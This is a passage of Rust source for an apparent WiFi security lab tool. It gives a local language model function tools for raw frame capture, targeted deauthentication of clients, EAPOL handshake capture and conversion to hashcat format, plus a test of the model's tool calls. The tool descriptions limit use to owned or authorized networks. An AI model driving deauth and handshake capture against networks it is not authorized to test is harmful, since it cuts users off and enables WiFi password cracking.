        {"type":"function","function":{"name":"usb_raw_rx","description":"Captura tramas 802.11 crudas por USB (EP 0x81) durante duration_secs y devuelve pcap. Util cuando Npcap no ve al cliente","parameters":{"type":"object","properties":{"duration_secs":{"type":"integer"}},"required":["duration_secs"]}}},
        {"type":"function","function":{"name":"convert_ethernet_eapol","description":"Convierte un pcap de RX crudo a .22000 real (M1+M2 / PMKID), con SSID y BSSID","parameters":{"type":"object","properties":{"pcap_path":{"type":"string"},"ssid":{"type":"string"},"bssid":{"type":"string"}},"required":["pcap_path","ssid","bssid"]}}},
        // AIC8800D80 (WinUSB): única vía RF MEDIDA con esta antena (2026-12-03).
        // Sin monitor (0 tramas, medido 2026-11-27); trabaja con frecuencia en MHz.
        {"type":"function","function":{"name":"aic_handshake","description":"AIC8800D80: deauth + captura EAPOL + .22000 por WinUSB (UAC); el crack se delega al plan dirigido (no lanza hashcat). Solo redes propias/autorizadas; .cracked solo si el plan crackea de verdad","parameters":{"type":"object","properties":{"bssid":{"type":"string"},"freq":{"type":"integer"},"ssid":{"type":"string"},"client":{"type":"string"},"count":{"type":"integer"},"scan_secs":{"type":"integer"},"observe_secs":{"type":"integer"}},"required":["bssid","freq","ssid"]}}},
        {"type":"function","function":{"name":"aic_scan_clients","description":"AIC8800D80: escaneo SOLO LECTURA de clientes asociados al BSSID (por frecuencia en MHz, no por canal); úsalo antes de aic_deauth","parameters":{"type":"object","properties":{"bssid":{"type":"string"},"freq":{"type":"integer"},"scan_secs":{"type":"integer"},"observe_secs":{"type":"integer"}},"required":["bssid","freq"]}}},
        {"type":"function","function":{"name":"aic_deauth","description":"AIC8800D80: deauth dirigido por WinUSB a un cliente REAL ya detectado (nunca broadcast ciego); devuelve assoc/auth observados","parameters":{"type":"object","properties":{"bssid":{"type":"string"},"freq":{"type":"integer"},"client":{"type":"string"},"flood_secs":{"type":"integer"},"reason":{"type":"integer"},"tail_secs":{"type":"integer"}},"required":["bssid","freq","client"]}}}
    ]);

    // Hermes XML: inyectar tools en system prompt (fallback para modelos sin native tool calling).
    let tools_json = serde_json::to_string(&tools).unwrap_or_default();
    let system_msg = format!(
        "You are a function calling AI model. You are provided with function signatures. You may call one or more functions. \
         For each function call return a JSON object with function name and arguments inside <tool_call></tool_call> tags. \
         Available tools:\n<tools>\n{}\n</tools>",
        tools_json
    );

    let body = serde_json::json!({
        "model": model,
        "messages": [
            {"role":"system","content":system_msg},
            {"role":"user","content":prompt}
        ],
        "tools": tools,
        "stream": false,
        "options": { "num_predict": crate::lab_config::num("ollama.numPredict", OLLAMA_NUM_PREDICT as u64) as u32, "temperature": crate::lab_config::float("ollama.temperature", OLLAMA_TEMPERATURE) }
    });

    match client.post("http://localhost:11434/api/chat").json(&body).send().await {
        Ok(resp) if resp.status().is_success() => {
            #[derive(serde::Deserialize)]
            struct TC { function: Option<TCFunc> }
            #[derive(serde::Deserialize)]
            struct TCFunc { name: String, arguments: Option<serde_json::Value> }
            #[derive(serde::Deserialize)]
            struct Msg { content: Option<String>, tool_calls: Option<Vec<TC>> }
            #[derive(serde::Deserialize)]
            struct ChatResp { message: Option<Msg> }
            match resp.json::<ChatResp>().await {
                Ok(cr) => {
                    let msg = cr.message.unwrap_or(Msg { content: None, tool_calls: None });
                    let content = msg.content.unwrap_or_default();
                    let mut tcs: Vec<ToolCall> = msg.tool_calls.unwrap_or_default()
                        .into_iter()
                        .filter_map(|tc| tc.function.map(|f| ToolCall { name: f.name, arguments: f.arguments.unwrap_or(serde_json::json!({})) }))
                        .collect();
                    // Fallback Hermes XML: parse <tool_call>{"name":..., "arguments":{...}}</tool_call>
                    if tcs.is_empty() {
                        let re = regex::Regex::new(r"<tool_call>\s*(\{.*?\})\s*</tool_call>").unwrap();
                        for cap in re.captures_iter(&content) {
                            if let Ok(v) = serde_json::from_str::<serde_json::Value>(&cap[1]) {
                                let name = v.get("name").and_then(|x| x.as_str()).unwrap_or("").to_string();
                                let args = v.get("arguments").cloned().unwrap_or(serde_json::json!({}));
                                if !name.is_empty() { tcs.push(ToolCall { name, arguments: args }); }
                            }
                        }
                    }
                    OllamaToolsResult { success: true, response: content, tool_calls: tcs, error: None }
                }
                Err(e) => OllamaToolsResult { success: false, response: String::new(), tool_calls: vec![], error: Some(e.to_string()) },
            }
        }
        Ok(resp) => OllamaToolsResult { success: false, response: String::new(), tool_calls: vec![], error: Some(format!("HTTP {}", resp.status())) },
        Err(e) => OllamaToolsResult { success: false, response: String::new(), tool_calls: vec![], error: Some(e.to_string()) },
    }
}

#[cfg(test)]
mod ollama_lab {
    use super::*;

    /// E2E REAL del backend: commands::ollama_tools -> HTTP /api/chat -> Ollama.
    /// Requiere Ollama en localhost:11434 con el modelo cargado. Ignorado por
    /// defecto (como los lab_* de HW) para no romper `cargo test` en otras máquinas.
    #[tokio::test]
    #[ignore = "requiere Ollama en localhost:11434 con qwen2.5:7b"]
    async fn lab_ollama_tools_real() {
        let r = ollama_tools(
            "Seguridad WiFi, redes propias o autorizadas. Empieza con scan_networks. Solo tool_calls.".to_string(),
            Some("qwen2.5:7b".to_string()),
        ).await;
        assert!(r.success, "ollama_tools falló: {:?}", r.error);
        let names: Vec<String> = r.tool_calls.iter().map(|t| t.name.clone()).collect();
        eprintln!("[ia] ollama_tools tool_calls reales: {:?}", names);
        assert!(!names.is_empty(), "sin tool_calls; response={}", r.response);
        assert!(names.iter().any(|n| n == "scan_networks" || n == "verify_channel_rf" || n == "detect_clients"),
            "ninguna herramienta de la lista blanca: {:?}", names);
    }
}
